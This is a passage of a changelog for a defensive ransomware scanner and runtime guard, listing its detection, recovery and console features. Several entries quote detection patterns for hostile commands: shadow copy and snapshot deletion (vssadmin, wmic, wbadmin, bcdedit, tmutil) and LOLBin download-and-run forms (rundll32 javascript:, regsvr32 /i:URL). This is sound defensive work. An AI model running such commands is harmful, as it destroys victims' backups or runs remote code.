  false positives on 1,400 generated and 42,329 real files.
- Text and PDF files (up to 64 MiB) are now checked whole too: text by random
  windows and by small clusters of control bytes that are invalid UTF-8, PDF by
  inflating every FlateDecode stream, scanning the syntax between streams and
  reading each stream's `/Length`. "10 chunks of 1 %" on real files: `.txt`
  431/445 (32 before), `.json` 1,135/1,179 (44), `.pdf` 239/500 (26); 0 false
  positives on 81,010 real text-like files and 599 real PDFs. New defaults:
  `PDF_INFLATE_BUDGET`, `TEXT_CLUSTER_*`, `TEXT_MIN_CLUSTERS`.
- JPEG: an end-of-image marker that random bytes formed no longer ends the
  walk when random bytes follow it (and no appended JPEG, archive or video),
  so a chunk that happens to start with one is still found.
- PNG: every chunk's CRC is checked whatever its bytes look like, with known
  damage excused (one flipped bit, a zeroed sector, no valid chunk at all, a
  cut-off file); Pillow's deliberately broken PNG is no longer flagged.
  OLE (`.doc .xls .ppt .msg`): the whole compound file is checked (header,
  DIFAT, FAT, MiniFAT, directory, Excel records, PowerPoint record tree, Word
  FIB and text) instead of sampled sectors. Small Office members: a compressed
  member that fails counts at any size. "10 chunks of 1 %" on the 2,770-file
  report: 2,126 (1,563 before); PNG 806/815 (256), OLE 9/11 (0), Office Open
  XML 126/127 (122); false positives 0 (1 before). New defaults:
  `PNG_TAIL_MIN`, `PNG_BITFLIP_MAX_BYTES`, `OLE_SECTOR_SLACK`,
  `OLE_BAD_ENTRIES`, `BIFF_MAX_RECORD`; `MIN_OVERLAP` removed.

### Added (tamper protection, Claude Duet test)

- `--install-service` / `--remove-service` (administrator / root): the
  background mode as a system service (systemd unit, LaunchDaemon, Windows
  service as LocalSystem with a security descriptor that lets only SYSTEM and
  Administrators stop, change or delete it). It restarts when killed.
  `--service-env NAME=VALUE` sets its settings. ctypes only on Windows, no new
  dependency.
- `core/tamper.py`: the `--service-run` supervisor restarts the worker with
  backoff, resumes or replaces a frozen worker (heartbeat), and the run
  markers report an unclean stop at the next start. New alert kind `tamper`
  (additive) to every channel: `service_unclean_stop`, `service_stopped`,
  `worker_exited`, `worker_frozen`, `integrity_changed`. New setting
  `SERVICE_STATE_DIR`; new thresholds in docs/TAMPER_PROTECTION.md section 4.
  No existing weight, threshold, YARA rule or result field changed.
  Kernel-level self-protection (PPL/ELAM, BPF-LSM, Endpoint Security) is design
  only.
### Added (shadow copy deletion through WMI or the VSS API, Claude Duet test)

- The ETW guard also stops a process that deletes shadow copies with no
  tell-tale command line (`core/vss_guard.py`): a local WMI operation that
  deletes a `Win32_ShadowCopy` or changes `Win32_ShadowStorage`
  (Microsoft-Windows-WMI-Activity, client process id), and a process that
  loaded `vssapi.dll` when the number of shadow copy devices drops. New
  defaults: `API_WINDOW_SECONDS` 300, `COUNT_INTERVAL_SECONDS` 1, a built-in
  allow list of Windows components; new setting `VSS_API_ALLOW`. Verdict
  reasons name the route. No existing weight or threshold changed; ctypes
  only, no new dependency.

### Added (remote encryption over a network share, Claude Duet test)

- When the runtime guard trips on a file server writing for a client (an
  `smbd` child on Linux; an SMB session on Windows, where the kernel `System`
  process is the writer), it ends that client's session and blocks the
  client's address on the SMB ports instead of stopping the server
  (`core/remote_sessions.py`, `docs/REMOTE_ENCRYPTION.md`). Linux: kills only
  that `smbd` child and adds `iptables`/`ip6tables` rules; Windows: a second
  guard reads `Get-SmbOpenFile`, runs `Close-SmbSession` and adds a firewall
  rule. `--unblock-remote` removes the recorded blocks.
- New settings: `REMOTE_GUARD`, `REMOTE_GUARD_BLOCK`, `REMOTE_GUARD_PORTS`
  (445,139), `REMOTE_GUARD_NEVER_BLOCK`, `REMOTE_GUARD_POLL_SECONDS` (0.5),
  `SAMBA_CONF`. Webhook: new optional `remote` key; email reason code
  `runtime_remote_session`. No existing weight or threshold changed; no new
  Python dependency (Samba's own `smbstatus` is used when present).

### Added (macOS Endpoint Security helper, Claude Duet test)

- `deploy/macos-es`: a C Endpoint Security client (`NOTIFY_CLOSE` modified,
  `NOTIFY_RENAME`, `NOTIFY_EXEC` for `tmutil`/`diskutil`), packaged as a system
  extension with a Swift host app that activates it, and `build.sh` (ad-hoc,
  or Developer ID with provisioning profiles). Observes only.
- `core/runtime_es.EsSource` (`RUNTIME_GUARD_SOURCE=endpointsecurity`, tried
  first by `auto` on macOS): reads the helper's JSON lines from the system
  extension's root-only socket, or starts the helper named by
  `RUNTIME_ES_HELPER`. Falls back to FSEvents when it is not installed or not
  entitled.
- New defaults (for review): macOS recovery-inhibition patterns `tmutil
  delete|deletelocalsnapshots|thinlocalsnapshots|disable` and `diskutil apfs
  deleteSnapshot` trip the guard on their own. No existing weight or threshold
  changed; no new Python dependency (the build needs the Xcode command line
  tools).
- Running it needs Apple's entitlement, signing and notarization:
  `docs/MACOS_ENDPOINT_SECURITY.md`. CI builds it, checks the signature and
  that the helper reports `not_entitled`; kernel events are not tested.

### Added (macOS runtime protection without the entitlement, Claude Duet test)

- `core/runtime_macos.FsEventsSource` (`RUNTIME_GUARD_SOURCE=fsevents`, picked
  by `auto` on macOS): FSEvents for what changed, libproc in-process for who
  wrote it (write counters, open files with their write flag, folder handles,
  working folder), sampled every 50 ms while files change. Replaces the `lsof`
  lookup there, which was too slow for writers that open, write and close a
  file in milliseconds. Observes only; needs no entitlement; without root it
  sees only the user's own processes.
- `tools/encryption_simulator.py --walk`: overwrite each file as the folder
  listing reaches it, keeping the folder open, as walking encryptors do.
- New constants (documented defaults): `IDLE_INTERVAL` 1 s, `HOT_INTERVAL`
  0.05 s, `HOT_SECONDS` 3 s, `MEMORY_SECONDS` 5 s, `MAX_CPU_SHARE` 0.25. No
  existing weight or threshold changed; no new dependency.

### Added (fileless and in-memory checks, Claude Duet test)

- `core/fileless.py`: the runtime guard also looks at what a process is.
  Command lines (encoded PowerShell, in-memory assembly loads, download and
  run, LOLBins such as `rundll32 javascript:` and `regsvr32 /i:URL`), executable
  memory without a file and RWX regions (Linux and Windows), programs running
  from a memfd (Linux), and YARA on process memory with the new
  `rules/memory/` rules. High findings trip alone; medium ones lower the bar
  for that process to 3 encrypted-looking files for 300 s; low ones are only
  logged. The ETW process-start events feed the same classifier on Windows.
- New settings `RUNTIME_FILELESS`, `RUNTIME_FILELESS_YARA`,
  `RUNTIME_FILELESS_INTERVAL` (on, on, 1 s). New thresholds of this layer only;
  no existing weight, threshold, YARA rule or the result schema changed
  (`FileEvent` gained an optional `severity` field). No new dependency
  (yara-python was already one).
- `tools/fileless_simulator.py` (harmless; it only sleeps) and
  `tools/fileless_fp_check.py` (false positives on ordinary processes, run in
  the host-protection CI job on Linux, Windows and macOS).
### Added (guard benchmark, Claude Duet test)

- `tools/guard_benchmark.py`: measures the runtime guard's CPU, memory and
  time per batch of events while idle and under an ordinary office-file
  workload (false trips must be zero), and the time from the first encrypted
  file to the stop of the harmless simulator. Throwaway files only; only the
  simulator it starts may be stopped. CI runs it as a non-blocking step with
  Python 3.12 on each OS and uploads the JSON. No new dependency; no detection
  weight, threshold, rule or schema changed.
### Added (demo, Claude Duet test)

- `tools/demo_guard.py`: a narrated demo for a live show or a recording. The
  harmless simulator encrypts throwaway documents, the runtime guard stops it,
  and the encrypted files are restored and checked byte for byte.
  `docs/DEMO.md` has the commands and a 3-minute shot list. No new dependency.
### Fixed (runtime guard: copied videos counted as encrypted, Claude Duet test)

- `detect_format()` knows media containers: `isobmff` (MP4, MOV, M4A, 3GP),
  `matroska` (WebM, MKV), `ogg`, `flac`, `id3` (MP3) and `riff-media` (WAV,
  AVI), each checked by structure. A copy of short MP4/WebM clips no longer
  trips the runtime guard (217 media files: 28 counted before, 0 after);
  random data and the encryptor traces are counted as before. No weight,
  threshold or YARA rule changed. Table in docs/RUNTIME_PROTECTION.md 4.2.

### Added (runtime-guard trace replay, Claude Duet test)

- `core/runtime_replay.py`, `tools/replay_events.py`: replay recorded or
  written event traces (file source or raw ETW records) through the runtime
  guard on any platform, with no privileges and no real processes.
- 18 bundled traces (`tests/data/replay/`, written by
  `tools/make_replay_traces.py`): 7 encryptor scenarios that must trip, 7 busy
  benign ones that must not, and 4 known gaps (a video copy that trips; slow,
  fan-out and header-keeping encryptors that do not). Replayed in every CI job
  by `tests/test_runtime_replay.py`.

### Added (Windows shadow copies, Claude Duet test)

- The ETW runtime guard also watches process starts
  (Microsoft-Windows-Kernel-Process) and stops a process whose command line
  deletes shadow copies or backups (`vssadmin delete shadows`, `wmic
  shadowcopy delete`, `wbadmin delete catalog`, `bcdedit ... recoveryenabled
  no`; the PE layer's T1490 patterns). One such command trips it.
- `--recover-shadows DEST --recover-under DIR`: copies the newest good Volume
  Shadow Copy version of each missing, encrypted or partly encrypted file
  into a new folder (`core/shadow_copies.py`; read only, never overwrites).
  New constants: `MAX_FILE_BYTES` 256 MiB, `MAX_FILES` 100,000 per shadow.
  No existing weight or threshold changed; no new dependency.

### Added (Windows runtime protection with ETW, Claude Duet test)

- `core/runtime_etw.py`: a Windows event source for runtime protection. A
  private real-time ETW session on the Microsoft-Windows-Kernel-File provider
  names the process behind each write, like fanotify on Linux, so a fast
  encryptor that never holds a file open is still attributed. Needs
  administrator rights; used by `RUNTIME_GUARD_SOURCE=auto` when available, or
  forced with the new value `etw`. ctypes only, no new dependency. It observes
  and cannot block; a blocking minifilter driver stays designed only (it needs
  Microsoft driver signing). New constants (no existing weight or threshold
  changed): `SETTLE_SECONDS` 0.5, `MTIME_SLACK` 0.05 s, `MAX_OPEN_OBJECTS` 200,000, `MAX_QUEUE`
  100,000, session buffers 8 KiB x 64 to 512, flush every 100 ms (`FLUSH_MS`). CI runs the ETW
  tests on the Windows runners as administrator, where a skip is a failure.
### Fixed (self-pentest, Claude Duet test)

- Containment no longer protects a process by its name alone. A protected name
  (svchost.exe, explorer.exe, systemd, Finder ...) counts only when the program
  runs from a system folder; malware using such a name elsewhere (ATT&CK
  T1036.005) is stopped. The path is read from /proc (Linux),
  QueryFullProcessImageNameW (Windows) or `ps -o comm=` (macOS); when it cannot
  be read the name still protects. The runtime guard's writer lookup uses the
  same rule.

### Added (runtime protection, Claude Duet test)

- Self-pentest fix: a restore can no longer write outside its destination
  folder through a stored path that holds `..`.

- Runtime protection (`RUNTIME_GUARD`, off by default, desktop background mode
  only): follows which process writes encrypted-looking files or ransom notes
  in the protected folders and suspends (or kills) it with its children, then
  alerts through the outbox (new alert kind `runtime`) and runs the canary
  response actions listed in `RUNTIME_GUARD_RESPONSE`. Linux as root uses
  fanotify (`core/runtime_sources.py`); every other platform uses file events
  plus the open-files lookup of the canary containment. New layer thresholds:
  10 encrypted-looking files in 10 s, or 3 with a ransom note. No existing
  weight, threshold, rule or result field changed. Design, measurements and
  the Windows ETW / macOS Endpoint Security plans: `docs/RUNTIME_PROTECTION.md`.
- `tools/encryption_simulator.py`: a harmless test encryptor that works only in
  a marked folder under the system temporary folder.
- CI runs the fanotify tests as root on Linux.
- File recovery (`RECOVERY_STORE`, needs `RUNTIME_GUARD`): a baseline copy of
  the protected files and a copy of every later good write, in a private,
  content-addressed, size-capped store (`core/recovery.py`). Copies written by a
  process the guard stopped are dropped, so a half-encrypted file is never the
  one restored. `--recover-list` and `--recover DEST` (into a new folder, never
  overwriting) also list `partial` files whose start became random in part
  (intermittent encryption, or an encryptor stopped mid-file), and files that
  were emptied (an encryptor stopped after truncating, before writing), and
  plain files now full of random bytes that happen to start like a PGP packet
  (about 1 in 2,000 random buffers). New defaults: 1024 MB total, 32 MB per file, 3 copies per file.
### Added (signed rule packs through the console, Claude Duet test)

- Console: `POST /v1/rulepacks` (admin) stores a signed rule pack after
  checking it against `AEGIS_CONSOLE_RULEPACK_PUBLIC_KEYS` and refusing a
  version that is not newer; `GET /v1/rulepacks` lists them; agents read
  `GET /v1/rulepacks/latest` and `GET /v1/rulepacks/VERSION`. The newest
  `AEGIS_CONSOLE_RULEPACKS_KEEP` (5) are kept. CLI: `publish-rulepack`,
  `list-rulepacks`; Docker: `install-console.sh --rulepack-key`,
  `--publish-rulepack`.
- Agent: `CONSOLE_RULEPACK_UPDATES` (off by default) installs the console's
  newest pack at each heartbeat, after checking it again with this machine's
  own `RULEPACK_PUBLIC_KEYS`, the announced SHA-256 and the usual pack checks.
  The heartbeat reports the pack in use; the overview shows it.
- `core.rulepack.verify_pack_bytes` (the same checks for a pack in memory) and
  a per-path body limit in `api.limits.BodyLimit` (only the pack upload gets
  50 MiB; every other console path keeps 256 KiB).

### Added (central console in Docker, Claude Duet test)

- `docker-compose.console.yml`: the console as its own container (server
  image, uid 10004, read-only root, no capabilities, TLS always on, SQLite in a
  volume, admin token from a Docker secret).
- `deploy/install-console.sh`: one command makes the admin token and a
  self-signed certificate (or takes `--cert`/`--key`, and `--client-ca` for
  mutual TLS), starts the console, checks it, and adds agents
  (`--add-agent NAME`); `--uninstall [--purge]` removes it.
- `AEGIS_CONSOLE_ADMIN_TOKEN_FILE`: the admin token can be read from a file.
- CI: `.github/workflows/console-docker.yml` installs it, posts an alert as an
  agent, reads it as the admin, runs the install again and purges it.

### Changed (central console: TLS, mutual TLS and auth review, Claude Duet test)

- Self-pentest fixes: alerts and heartbeats with NaN or Infinity are refused
  (one such alert used to make GET /v1/events fail until it aged out), deeply
  nested JSON (over 64 levels, `MAX_JSON_DEPTH`, checked before parsing so it
  holds on every Python version) is refused with 400 instead of a server error, an oversized
  heartbeat status is marked instead of stored as broken JSON, and each agent's
  stored alerts are capped at AEGIS_CONSOLE_MAX_MB_PER_AGENT (256 MiB).

- The console can serve TLS itself (`AEGIS_CONSOLE_TLS_CERT`/`_KEY`) and
  require client certificates from an agents CA (`AEGIS_CONSOLE_TLS_CLIENT_CA`,
  mutual TLS). Agents can pin the console's CA (`CONSOLE_CA_FILE`) and present
  a certificate (`CONSOLE_CLIENT_CERT`/`_KEY`).
- `aegis-console serve` refuses plain HTTP on a non-loopback address unless
  `AEGIS_CONSOLE_ALLOW_PLAIN_HTTP=1`.
- Separate lock-out tables for admin and agent tokens; a valid agent token is
  served from a locked address (a shared proxy address can no longer be used
  to cut every agent off), and agent successes no longer reset the admin
  failure count.
- Each agent keeps at most `AEGIS_CONSOLE_MAX_EVENTS_PER_AGENT` (50,000)
  alerts, oldest removed first. The admin page refuses framing.

### Added (central console, Claude Duet test)

- `aegis-console` (`api/console.py`): one server that collects alerts and a
  heartbeat from many machines. FastAPI and SQLite (the existing `[api]`
  extra, no new dependency). One admin token reads everything; each machine
  gets its own agent token (`add-agent`, stored as a SHA-256 hash,
  `revoke-agent`). Reuses the scan API's abuse limits. HTML overview with
  every value escaped and a strict Content-Security-Policy.
- Agent side (`core/console_client.py`): a third alert-outbox channel,
  `console`, beside the webhook and e-mail, so alerts survive a console outage.
  New settings `CONSOLE_URL`, `CONSOLE_TOKEN` (a secret, keyring-capable),
  `CONSOLE_MIN_VERDICT` (default `Medium`) and `CONSOLE_HEARTBEAT_MINUTES`
  (default 5). Validation refuses plain http to a remote console. Off unless
  both URL and token are set; no existing weight, threshold, rule or result
  field changed. See `docs/CONSOLE.md`.
### Added (MITRE ATT&CK mapping, Claude Duet test)

- `docs/ATTACK_MAPPING.md`: every scoring indicator, YARA rule and runtime
  check mapped to ATT&CK techniques (with the pull request that added each), plus an
  honest list of gaps. `tests/test_attack_mapping.py` fails when an indicator
  or rule is missing from the page. Docs and a test only; no detection change.
### Added (self-pentest, Claude Duet test)

- `docs/SELF_PENTEST.md`: STRIDE threat model of runtime protection, file
  recovery and the central console; six findings with severity, reproduction
  and the PR that fixes each (#104, #117, #126); what was checked and sound;
  residual risks.
### Added (one-command install, Claude Duet test)

- `python build.py --installer` (or `tools/make_installer.py deb|inno`) wraps the
  folder build in a native installer: a `.deb` (bundle in `/opt/aegis-sentinel`,
  launchers in `/usr/bin`, menu entry) and a per-user Windows setup made with
  Inno Setup 6 (no admin rights, Start-menu entries, optional user PATH entry
  removed again on uninstall). Both unsigned; SHA-256 added to `SHA256SUMS`.
- `deploy/install.sh`: the Docker deployment in one command (secrets, your or a
  self-signed certificate, settings in `deploy/install.env`, start, `/ready`),
  safe to run again; `--uninstall [--purge]` removes it.
- CI `installers.yml` builds each installer, installs it, runs the release smoke
  test against the installed program and removes it; the server job installs,
  scans through TLS, re-runs and purges.
### Added (code-quality gates, Claude Duet test)

- Coverage floor raised from 85 % to 93 % (the measured baseline, 93.11 %).
- `tools/mypy_strict_ratchet.py`: `mypy --strict` errors per package may only
  go down (baseline 1,057 errors with mypy 2.4.1, in `tools/mypy_strict_baseline.json`).
- `sbom.yml` and `tools/sbom_scan.py`: CycloneDX SBOMs of the server image's
  Debian and Python packages and of the desktop lock, looked up in OSV; fails
  on a known vulnerability that has a fixed version. Weekly and on pull requests
  that change the image or a lock.
- `fuzz-smoke.yml` and `fuzz/fuzz_pe_rar_ole.py`: five minutes of atheris
  fuzzing of the PE analyzer, RAR walking and OLE macro and integrity parsing
  on pull requests that change them. See docs/CODE_QUALITY.md.
- Server image: the 58 fixable advisories the first scan found are cleared.
  Newest `python:3.12-slim-trixie` digest (Python unchanged at 3.12.16),
  `apt-get upgrade` in the server stage, the venv's pip upgraded to 26.3.1 from
  the new hash-pinned `requirements-pip.lock`, and the base image's own pip
  removed. `requirements-pip.lock` is compiled from `requirements-pip.txt`, so
  the monthly lock refresh and the pip-audit gates cover it like the other locks.
  Debian patch versions now follow the build day.
### Added (SIEM export, Claude Duet test)

- `core/siem.py`: alerts to a SIEM as RFC 5424 syslog (octet-counted framing,
  RFC 5425) over TLS or TCP, as ECS 8.11 JSON or CEF. A third outbox channel,
  so a SIEM that is down gets the alert later. Settings `SIEM_URL`,
  `SIEM_FORMAT`, `SIEM_MIN_VERDICT`, `SIEM_SYSLOG_FACILITY`, `SIEM_CA_FILE`,
  `SIEM_CLIENT_CERT`, `SIEM_CLIENT_KEY`; desktop only. See docs/SIEM.md.
### Changed (performance, Claude Duet test)

- Byte counting for entropy and chi-square uses numpy from 64 bytes up
  (before: only from 64 KiB; chi-square never). Same values, about 13 % less
  scan time on 1,000 corpus files and 7x faster `looks_encrypted` on a
  64 KiB head. `docs/PERFORMANCE_NATIVE.md` records why no Rust extension is
  added.
### Added (Claude Duet test)

- Detector plugins: an installed package can add a detection layer through the
  `aegis_sentinel.detectors` entry point group. Off unless named in `PLUGINS`;
  findings are reported and scored only when `PLUGIN_MAX_POINTS` is above 0
  (statistical category, so a plugin alone stays at Low). `docs/PLUGINS.md`,
  `tools/plugins.py` and an example plugin.

### Fixed (code review 2026-12-07, batch 4.1: missed malicious input)

Indicator registry `2026.12.08-1`. Evidence: `docs/VERIFICATION_MATRIX.md`
section 39 (part 4.1); finding IDs: `docs/FINDINGS_REGISTER.md` section 7.

- CR-32: the folder monitor skipped any folder in the system temp folder whose
  name started like one of the scanner's own (`hrd_`, `aegis_worker_`, ...), so
  a payload in `<temp>/hrd_evil/` was never scanned. The scanner now records
  the temporary folders it makes (`engine/own_temp.py`) and skips only those.
  The record lives in `engine`, not `detectors`: importing it from `detectors`
  loaded every detector into the scan process (about 200 MB instead of 30 MB).
- CR-35: Python's e-mail parser stops near 1,000 nested multiparts, and such a
  message read "not analysed" with its attachments unscanned. The analyzer now
  reads every part flat, scans the attachments, and reports the lost nesting
  as partial (`mail.structure_not_kept`).
- CR-12: scanned PDFs are read by OCR whenever Tesseract is installed, not
  only with an LLM; without OCR an image-only PDF is partial. The YARA rules
  also read the extracted text of PDFs and Office files, judged as prose
  (`file_ext` "txt"); rules only the text matched are in `yara.text_matches`.
  `--capabilities` reports OCR under `ocr`.
- CR-9: prompt injection hidden in HTML (inline `display:none`,
  `visibility:hidden`, a zero or 1-unit font, `opacity:0`, `mso-hide:all`,
  zero size, or the `hidden` attribute) in a web page or an e-mail HTML body
  is a confirmed attempt. Hidden HTML without injection phrasing is not scored.
  The hidden text is read by a linear tag reader, not the stdlib HTMLParser,
  which is quadratic on unclosed tags before CPython 3.12.11 and 3.9.23
  (1 MB of `<a` took about 17 minutes on 3.12.10).
- CR-7: random bytes behind an Office name (a file encrypted by ransomware)
  stay `encrypted_content` and now read complete: the macro parser's failure
  on ciphertext or non-document content is not a gap.
- CR-8: an unsigned program that imports the injection chain and also hides
  its code (packed, writable code, run-time imports, appended program or
  encrypted data) gets `pe_injection_corroborated` (20) and reaches High.
- CR-6: TLSH on text measures its vocabulary and line shape, so documents
  built on one template match closely. In a document (text, web page, XML,
  RTF, MHT, PDF or Office file) a fuzzy match with no other hard evidence is
  capped at `W_FUZZY_DOCUMENT_ALONE` (45, Medium); programs, and documents with
  other hard evidence, keep `W_FUZZY` (72). `file_integrity.document` says
  which applied.
- CR-10: no change; a disc image with a program in it, attached to an e-mail,
  already scores Critical 80. A test locks it.

### Fixed (code review 2026-12-07, batch 4.2: wrong results from bad values)

Detection weights, thresholds and YARA rules are unchanged; the 60-file inert
corpus scores the same before and after. Evidence: `docs/VERIFICATION_MATRIX.md`
section 39 (part 4.2); finding IDs: `docs/FINDINGS_REGISTER.md` section 7.

- CR-26: a weight override file with a value that is not a finite number of 0
  or more, or with a missing or unknown table key, is refused (`ValueError`;
  start-up reports `WEIGHTS_OVERRIDE`). A NaN contribution counts at its
  category cap, and the risk score is always within 0 to 100.
- CR-27: a CAPE signature severity is read leniently (a number, a numeric
  string, or low/medium/high/critical; otherwise 1), and a bad `malscore` reads
  as 0, so one odd field no longer loses the whole sandbox report.
- CR-28: the LLM verdict counts only as a JSON boolean or the strings
  `true`/`false` ("false" used to read as suspicious); any other verdict, and a
  NaN or infinite confidence, is no opinion with an error. The explanation is
  a string of at most 2,000 characters, and Ollama requests set `num_predict`.
- CR-29: the ML feature `entropy_tail` reads the file's real last 4 KiB, also
  past the 8 MiB sample. No model ships; a locally trained one needs
  retraining. The rule engine does not use this feature.
- CR-33: a worker reply with an integer too large for a float, a risk score
  outside 0 to 100, or contribution points outside 0 to 1,000 is an invalid
  reply (the file still fails closed), not an `OverflowError`.
- CR-34: `--import-database` refuses a file with no valid `md5Hash` row and
  reports refused rows (the current database is kept); `--resume-pid abc` is a
  usage error (exit 2); `%` in install paths is escaped in the systemd unit,
  the `.desktop` launcher and the cron line.
- CR-24: `evaluate.py` and `calibrate_weights.py` refuse a missing folder,
  labels file or features file (exit 2) instead of reporting "0 malicious";
  `tools/splits.load_families` reads both `sha256,family` and
  `sha256,type,family` and warns when no label was read; a non-JSON
  `build_fuzzy_db.py --merge` file is a clear error; a non-finite fitted
  coefficient never proposes a weight (it used to become 100).

### Fixed (code review 2026-12-07, batch 4.3: reporting, notices and exit codes)

- CR-1, CR-17: a one-off CLI scan (`--scan-now`, `--scan-file`) that did not
  cover or deliver everything now exits **4** and lists why: a scan folder that
  could not be read or does not exist (also in the report, as "Folders not
  read"), a file whose scan failed, a JSON Lines file not written, or alerts
  still in the outbox. Exit 3 keeps priority; background mode keeps running.
  `--flush-alerts` delivers the outbox once (exit 4 while any alert is queued).
- CR-13: an LLM request cut by the scan time limit says it did not answer in
  time, not "unreachable"; an archive stopped by the depth, ratio or member
  limit names that limit, not "the size limits (zip bomb)".
- CR-15: `--remove-canaries` (and the GUI) names the canaries it kept because
  they changed and the ones found renamed (`x.docx.lockbit`); neither is
  deleted.
- CR-16: every partial or locked scan sends an `incomplete_scan` notice with its
  reasons (codes `partial_scan`, `locked_content`, besides the CHM codes), not
  only a CHM gap. Not for a layer down on the whole install, nor a failed scan.
- CR-18: mailbox results name attachments after the `imap://` path, not the
  temporary folder the message was fetched into.

### Fixed (code review 2026-12-07, batch 4.4: services, settings and files)

- CR-11: the setting `virustotal_api_url` was never read (every VirusTotal
  call wrote the address in full); it is removed, and all calls use one
  address, `engine.external.VT_API`.
- CR-14: the quarantine vault and key folders are created 0700 on POSIX, and a
  0755 folder from an older install is tightened on first use.
- CR-19: `--background` handles SIGTERM (launchd, systemd stop) like Ctrl+C:
  a "stopped" log line, and the folder monitor and job threads are stopped.
- CR-21: `aegis-api` stops its spare workers in the app's shutdown hook, so
  their `aegis_worker_*` folders no longer stay after SIGTERM.
- CR-22: the intel client asks for the intel capabilities again after a call
  that could not reach intel and after 5 minutes, so `/ready` no longer shows
  a stopped intel service as up.
- CR-30 (GUI): a number field holding `inf` or `1e400` is refused with a
  message; only an `https://www.virustotal.com/` report link is opened; a
  mailbox result has no "Show in folder"; importing a hash database creates
  its folder.
- CR-36: containment compares each holder's start time right before stopping
  it and skips a process whose pid was reused.

### Fixed (code review 2026-12-07, part 4.5: deployment, tools and tests)

- `deploy/restore.sh` reads every archive through before it stops anything, so
  a damaged backup changes nothing; each volume is unpacked beside its old
  content, which is removed only once that worked. `deploy/backup.sh` makes the
  volume archives private inside the container. `deploy/isolation_check.py`
  probes with its own file instead of appending to the real allowlist (CR-31).
- The desktop Logs page shows the start of each line and the last lines when it
  opens (CR-37).
- The CI GUI tour holds its window in front for each screenshot and keeps only
  images that show the app, and removes its temporary folder (CR-23).
- The test session removes its temporary home folder (CR-20).
- The API tests use `httpx2` on Python 3.11 and later, as Starlette asks
  (CR-2).
- README: building `yara-python` on macOS with Python 3.14 (against
  `openssl@3`), checked by a new `quality` job (CR-25).
- Tests for the untested paths of `engine/config.py`, `engine/logs.py`,
  `core/tools.py` and `detectors/fuzzy_hash.py` (CR-3).

### Added

- Six YARA rules for current delivery tricks and extortion (part 5.10, B1;
  Claude Duet test run, #97): ClickFix pages that copy a
  fetch-or-decode command and tell the reader to press Win+R or Win+X; Internet
  shortcuts (`.url`) whose target is a remote share or a program download;
  `search-ms:` links to a WebDAV share; `.msc` consoles that load `apds.dll`,
  hold `javascript:` or run a script host that fetches or decodes something;
  ESXi scripts that kill or power off VMs before encrypting, with a ransom
  contact; and data-theft extortion notes with an anonymous contact (medium).
  The rules use the existing YARA weights; no weight, threshold or layer
  changed. They were checked on inert synthetic examples and 174,376 benign
  files only, **not on real samples** (that waits on M1 in the isolated VM), so
  they are a starting point to tune. `.url` and `.msc` are not default scan
  types, so a folder scan skips them; a single-file scan, the API, archive
  members and mail attachments reach the rules.

- Archive inspection opens tar (`.tar`, `.tgz`, `.tar.gz`; plain, gzip, bzip2 or
  xz compressed) and single-file gzip (`.gz`) (CR-4). Their members go through
  every layer with the same limits and name checks as ZIP, 7z, RAR and ISO, so a
  program wrapped in a tar or gzip file is no longer hidden from the archive
  checks; before this such a file got only the generic layers (`unsupported`).
  Members are read from the stream and never written by `tarfile`. A link that
  points outside the archive is flagged like a ZIP path escape; links between
  members are not followed and not flagged. A gzip that expands more than the
  ratio limit, a declared size over the budget, and a tar header larger than
  8 MB (tarfile reads one whole) stop the unpacking as a decompression bomb.
  `.tar`, `.tgz` and `.gz` are now default scan types.

- macOS metadata members: `tar`, zip and Finder on macOS add a `._name`
  AppleDouble file for each file with extended attributes. Its bytes are not
  the named format, so `._report.pdf` read as a disguised PDF (Low, risk 15)
  and `._notes.txt` as unknown content (`unsupported`): a clean Mac-made
  archive was reported Low or not fully inspected. A member is now taken as
  metadata (`file_integrity.apple_metadata`) only when its name starts with
  `._` and its bytes are a well-formed AppleDouble v2 file holding only Finder
  info and an empty resource fork; the name alone clears nothing, and the
  generic layers still scan the bytes.

### Changed

- Linux: the worker and the helper programs it starts (7-Zip, unar, pdftoppm,
  Tesseract, box-js) now share one memory limit, as on Windows and macOS (PR-M1
  option C; part 5.12, Claude Duet test run, #99). The parent
  reads the resident memory of each busy worker's process group four times a
  second and stops the group when it is over `WORKER_MEMORY_MB` on two reads in a
  row; RLIMIT_AS still caps each process. A file whose helpers legitimately need
  much memory can now end as `scan_failed` with a memory reason on Linux too.

- Type checks (A2): mypy also checks the GUI (`aegis_gui`), the tools and the
  CLI (`RansomwareScanner.py`), 99 files instead of 71, in the quality job. The
  37 errors it found there were type descriptions, not behaviour: `CONFIG` is
  typed as a mapping of mixed values, `winreg` as `Any` (its names exist only
  in the Windows stubs), and the missing `Optional` and container annotations
  are added. One `type: ignore` remains, where the customtkinter stubs do not
  say that its widgets are tkinter frames.
- `tools/profile_layers.py` keeps layer times to the microsecond and prints them
  in milliseconds (CR-5). It rounded to 0.01 s before, so on a small corpus most
  layers read `0.00 s`. The shares were also taken from the rounded values: on
  the 60-file corpus prompt-guard showed 36.0 % instead of 32.2 %. The JSON
  written by `--out` keeps seconds, with six decimals.
- Alert outbox (A5): a refusal a retry cannot change (a webhook 4xx other than
  401, 403, 408, 409, 425 and 429; intel 403 "e-mail not configured" or 422)
  removes that channel's part with an error (`alert_rejected`, metric
  `<channel>_rejected`) instead of retrying it for 24 h. Intel's 429 waits the
  short 30 s pause instead of a growing one. New `OUTBOX_MAX_PENDING` (10,000):
  a new alert beyond it is not queued and is logged. A clock set back no
  longer holds an alert or its retry past the maximum age. `.alert.*.tmp`
  files a crash left are removed after an hour. An existing `OUTBOX_DIR` the
  user chose keeps its permissions; `pending/` and `sent/` stay owner-only.
  `flush()` counts gain `rejected`.
- API and intel (A5): a bearer token with a character outside visible ASCII
  (non-ASCII, a space, a tab or a newline) is refused at start-up with a clear
  message; HTTP clients cannot send such a token, so it never authenticated.
- Proxy (A5): the bundled Caddy's request-body cap follows
  `AEGIS_API_MAX_UPLOAD_MB` (1 MiB above it; 51 MiB by default) through the new
  entrypoint `deploy/proxy-start.sh`, in Docker Compose and Kubernetes. Raising
  the upload limit no longer needs a Caddyfile change and a proxy rebuild. A
  value that is not a number above 0 stops the proxy with a message.
- CI (A6): the test suite also runs on Python 3.13 and 3.14 (Linux), installing
  the whole lock; pip builds python-tlsh and, on 3.14, yara-python from source
  there. New monthly workflow `lock-refresh`: `tools/refresh_locks.py
  --upgrade`, pip-audit, install of the refreshed lock and the test suite with
  read-only access, then a separate job pushes `deps/lock-refresh` and opens or
  updates a pull request into main. Nothing is merged automatically.
- CI: GitHub sometimes finds no macOS arm64 runner for a queued job and cancels
